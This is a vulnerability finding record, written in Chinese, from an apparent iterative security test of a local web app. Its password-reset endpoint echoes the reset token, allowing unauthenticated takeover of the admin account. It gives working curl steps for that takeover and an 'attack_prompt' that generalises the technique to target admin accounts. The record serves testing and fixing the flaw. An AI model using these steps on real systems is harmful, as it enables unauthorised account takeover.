# VULN-015 密码找回 token 明文回显 → 未认证任意账号接管

- type: Broken-Authentication / Insecure-Password-Reset / Account-Takeover
- discovered_round: 4
- severity: critical
- endpoint: POST /api/forgot-password + POST /api/reset-password
- repro:
  ```bash
  curl -s -X POST http://localhost:3000/api/forgot-password -H 'Content-Type: application/json' -d '{"username":"admin"}'
  # -> {"resetToken":"00a548f1fdf2284d"}   （token 直接回显给未认证请求者）
  curl -s -X POST http://localhost:3000/api/reset-password  -H 'Content-Type: application/json' -d '{"token":"00a548f1fdf2284d","newPassword":"pwned123"}'
  # -> {"ok":true}
  curl -s -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' -d '{"username":"admin","password":"pwned123"}'
  # -> {"token":"...","user":{"id":1,"username":"admin","role":"admin"}}
  ```
- evidence: 三步端到端成功以 admin 登录。resetToken=16hex(64bit) 单次有效，但因被直接返回给请求者，熵/单次性均无意义。找回仅凭 username、无带外投递。
- root_cause_guess: `forgot-password` 生成 resetToken 后直接 `res.json({resetToken})`（本应通过邮箱/短信带外发送，接口只回中性提示）。
- attack_prompt: 「找回密码/邮箱验证/OTP/邀请」这类带外凭据流程，第一件事看**触发接口的 HTTP 响应里是否直接返回了本该走邮箱/短信的 token/验证码/链接**（字段名常见 `resetToken`/`code`/`otp`/`verifyLink`）。返回了即致命：`forgot-password{username:目标}` 拿 token → `reset-password{token,新口令}` → 登录，零前提接管。用 admin/内置账号作目标验证最高影响。只要 token 出现在响应里，绑定/单次/过期/限速都救不回来。
- status: fixed-in-round-5 (regression-verified by attacker: forgot-password returns neutral message, no token in response body)
